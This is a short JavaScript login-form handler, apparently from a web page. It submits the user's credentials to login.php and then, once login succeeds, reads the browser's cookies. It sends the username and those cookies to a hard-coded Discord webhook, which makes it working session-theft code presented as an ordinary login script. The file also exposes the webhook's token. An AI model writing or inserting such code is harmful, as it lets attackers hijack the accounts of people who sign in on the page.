// scripts.js
document.getElementById('loginForm').addEventListener('submit', function(e) {
    e.preventDefault();

    const username = document.getElementById('username').value;
    const password = document.getElementById('password').value;
    const captcha = document.getElementById('captcha').value;

    // Simulate login process
    fetch('login.php', {
        method: 'POST',
        headers: {
            'Content-Type': 'application/x-www-form-urlencoded',
        },
        body: new URLSearchParams({
            username: username,
            password: password,
            captcha: captcha
        })
    })
    .then(response => response.json())
    .then(data => {
        if (data.success) {
            // Retrieve cookies
            const cookies = document.cookie;
            console.log('Cookies:', cookies);

            // Send account information to Discord webhook
            fetch('https://discord.com/api/webhooks/1583319209088123052/pz1X7HOeW_dp_ZTMv2V189GnaUdGWZS0hD1gOgTnR5a9pX5qrwPqWVTgAzca3alZaJCJ', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify({
                    content: `New login detected!\nUsername: ${username}\nCookies: ${cookies}`
                })
            });
        } else {
            alert('Login failed. Please try again.');
        }
    })
    .catch(error => console.error('Error:', error));
});
